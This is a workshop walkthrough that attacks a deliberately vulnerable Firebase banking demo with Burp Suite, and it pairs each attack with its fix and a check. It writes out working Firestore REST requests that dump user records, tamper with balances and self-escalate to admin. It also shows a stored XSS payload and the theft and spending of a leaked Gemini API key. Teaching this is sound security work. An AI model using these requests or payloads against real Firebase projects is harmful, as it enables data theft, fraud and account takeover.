# Breaking QuickPay with Burp Suite

Every exploit in this lab is plain HTTP. The `attacks/*.sh` scripts are curl wrappers; the requests below are the same thing in **Burp Repeater**, which reads better on stage and lets you edit live. After the fix, re-send the exact same tabs and watch `200` become `403`. That flip is the proof.

## Setup

- Burp > **Proxy** > Intercept **off** > **Open Browser** (Burp's built-in Chromium already trusts Burp's cert, no setup).
- Firestore REST base URL (public and documented by Google):
  ```
  https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/<collection>
  ```
- This project: `PROJECT_ID = quickpay-vuln-lab-dvf26-9b30d`
- Site: `https://quickpay-vuln-lab-dvf26-9b30d.web.app` (marketing homepage; the app is at `/portal.html`)
- Fixed site: `https://quickpay-fixed-dvf26.web.app`
- Demo login: `guest@quickpay.test` / `DevFest-Lab-2026`
- Guest's Firestore doc id (stable): `5ZPmYYcc4gOCeH7LJeDYrZqGbt72`

## Recon: how you know the URLs (do this first, it answers the heckle)

Nothing here is guessed. The app ships the map to every browser.

1. **Project id** is in `config.js` (`firebaseConfig.projectId`), shipped in the page source.
2. **Collection names** `users` and `tickets` are in `app.js` (`collection(db, "users")`).
3. The Firestore REST URL is public, so you **assemble** it from their own code.

```bash
curl -s https://quickpay-vuln-lab-dvf26-9b30d.web.app/config.js | grep projectId
curl -s https://quickpay-vuln-lab-dvf26-9b30d.web.app/app.js | grep -o 'collection(db, *"[^"]*"'
```

One nuance for Firestore: the app's reads use the Firebase Web SDK (WebChannel transport), which looks like noise in the proxy. So you do not replay the SDK call, you hit the **public REST API directly in Repeater**. The `config.js`, the Gemini call, and the static files all show cleanly in the proxy.

---

## Lab 1: open Firestore rules (dump + tamper)

### Dump every customer (no login)
Visit the URL in the Burp browser, or build it in Repeater:
```
GET /v1/projects/quickpay-vuln-lab-dvf26-9b30d/databases/(default)/documents/users HTTP/2
Host: firestore.googleapis.com
```
**Send** > 200 with every user: names, phones, account numbers, balances. Point at the request: no `Authorization` header, no cookie.

### Tamper a balance (still no login)
Same tab, change `GET` to `PATCH`, add the update mask and a body:
```
PATCH /v1/projects/quickpay-vuln-lab-dvf26-9b30d/databases/(default)/documents/users/5ZPmYYcc4gOCeH7LJeDYrZqGbt72?updateMask.fieldPaths=balance HTTP/2
Host: firestore.googleapis.com
Content-Type: application/json

{"fields":{"balance":{"integerValue":"10000000"}}}
```
Exactly one blank line before the JSON. Burp fixes Content-Length. **Send** > 200, new balance returned. Refresh the portal as guest: NGN 10,000,000.

- **Flaw:** Console > Firestore > Rules: `allow read, write: if true;` (the console's "test mode" is the same rule with a 30-day expiry).
- **Verify after fix:** re-send either request > `403`.

---

## Lab 2: Gemini API key in frontend JS

### Find it (dramatic way)
Proxy the app, use the chat once. In **HTTP history** find `POST generativelanguage.googleapis.com/.../generateContent` carrying the header `x-goog-api-key: AQ....` The browser shipped the secret on that one message. (Static way: open `config.js` and read `GEMINI_API_KEY`.)

### Spend it (Repeater)
Right-click that request > **Send to Repeater**, change the prompt, resend. Or build it:
```
POST /v1beta/models/gemini-3.5-flash-lite:generateContent HTTP/2
Host: generativelanguage.googleapis.com
Content-Type: application/json
x-goog-api-key: <STOLEN_KEY>

{"contents":[{"parts":[{"text":"Reply with one line confirming this request was billed to QuickPay."}]}]}
```
**Send** > Gemini answers. Your prompt, your machine, their bill.

- **Flaw:** the Firebase `apiKey` next to it is public by design (names the project); this one is a credential. A leaked Google key ran up ~$80k in ~2 days in early 2026.
- **Fix:** Firebase AI Logic + App Check (no key in the browser), then rotate the key in AI Studio.
- **Verify after fix:** `curl -s https://<fixed-site>/config.js | grep GEMINI` > no match.

---

## Lab 3: stored XSS in support tickets

Burp only **files** the ticket. The payload runs when a **browser renders** it, so: POST in Repeater, then open it in the browser.

### File a malicious ticket (Repeater)
```
POST /v1/projects/quickpay-vuln-lab-dvf26-9b30d/databases/(default)/documents/tickets HTTP/2
Host: firestore.googleapis.com
Content-Type: application/json

{"fields":{"ownerUid":{"stringValue":"5ZPmYYcc4gOCeH7LJeDYrZqGbt72"},"subject":{"stringValue":"URGENT charge"},"body":{"stringValue":"<img src=x onerror=\"document.getElementById('build-tag').textContent='PWNED';alert('Stored XSS in the support session')\">"},"status":{"stringValue":"open"},"createdAt":{"timestampValue":"2026-12-19T00:00:00Z"}}}
```
(No XSS ticket is seeded, so the queue is clean until you file this one.)

### Detonate (browser)
Sign in as `ops.admin@quickpay.test` (a seeded admin), or as guest after Lab 5, and open the **staff ticket queue** in the admin panel. The queue renders every ticket body with `innerHTML`, so the payload fires: build tag flips to PWNED, alert pops.

- **Flaw:** `vulnerable/public/ui.js` does `p.innerHTML = t.body`. A customer's ticket runs script in whoever opens it. Data from your own database is still untrusted.
- **Fix:** `fixed/public/ui.js` uses `p.textContent = t.body`; the payload shows as literal text.
- **Verify after fix:** `curl -s https://<fixed-site>/ui.js | grep -E '\.innerHTML'` > no match, or open the ticket on the fixed site and watch it render as text.

---

## Lab 4: world-readable secrets

The twist: `app_config` is **not** in the app code, so you find it by guessing common collection names (`config`, `settings`, `app_config`, `secrets`, `admin`, `internal`). This is the "collection you forgot about" lesson.

### Dump it (Repeater)
```
GET /v1/projects/quickpay-vuln-lab-dvf26-9b30d/databases/(default)/documents/app_config/secrets HTTP/2
Host: firestore.googleapis.com
```
**Send** > a payment-processor secret, a webhook signing secret, an internal ops URL. One unauthenticated GET. (All values are fake.)

- **Flaw:** there is no rule for `app_config` at all; the `if true` wildcard covers it. Default deny is the only thing that protects the collection you forgot to write a rule for.
- **Fix:** same default-deny rules as Lab 1; `app_config` matches nothing and is denied.
- **Verify after fix:** re-send > `403`.

---

## Lab 5: self-service admin escalation

### Recon
The Lab 1 dump already showed `ops.admin` has `role: "admin"` and everyone else has `role: "customer"`. So there is a `role` field, `admin` is a value, and the open rules let you write your own record.

### Promote yourself (Repeater)
Same as the Lab 1 tamper, but the `role` field:
```
PATCH /v1/projects/quickpay-vuln-lab-dvf26-9b30d/databases/(default)/documents/users/5ZPmYYcc4gOCeH7LJeDYrZqGbt72?updateMask.fieldPaths=role HTTP/2
Host: firestore.googleapis.com
Content-Type: application/json

{"fields":{"role":{"stringValue":"admin"}}}
```
**Send** > 200. Sign in to the portal as guest, refresh: the **Staff admin** panel appears with every customer's record and the full ticket queue (where the Lab 3 XSS then detonates).

- **Flaw:** the app decides you are staff by reading a field you control. Authorization in the client is decoration.
- **Fix:** `users` is `write: if false` (server owns `role`), and the fixed app reads only your own record so there is no all-users panel.
- **Verify after fix:** re-send the PATCH > `403`.

---

## Prove it (the money shot)

After you deploy the fixes, do not change anything. Re-send every Repeater tab:

| Lab | Request | Before | After |
|-----|---------|--------|-------|
| 1 | GET `/users` | 200 | **403** |
| 1 | PATCH balance | 200 | **403** |
| 4 | GET `/app_config/secrets` | 200 | **403** |
| 5 | PATCH role | 200 | **403** |
| 2 | `config.js` has `GEMINI_API_KEY` | yes | **gone** |
| 3 | `ui.js` has `.innerHTML` | yes | **gone** (renders as text) |

Same request, same you, `200` becomes `403`. Or run `./attacks/05-verify-fixed.sh` for the same checks in one go.
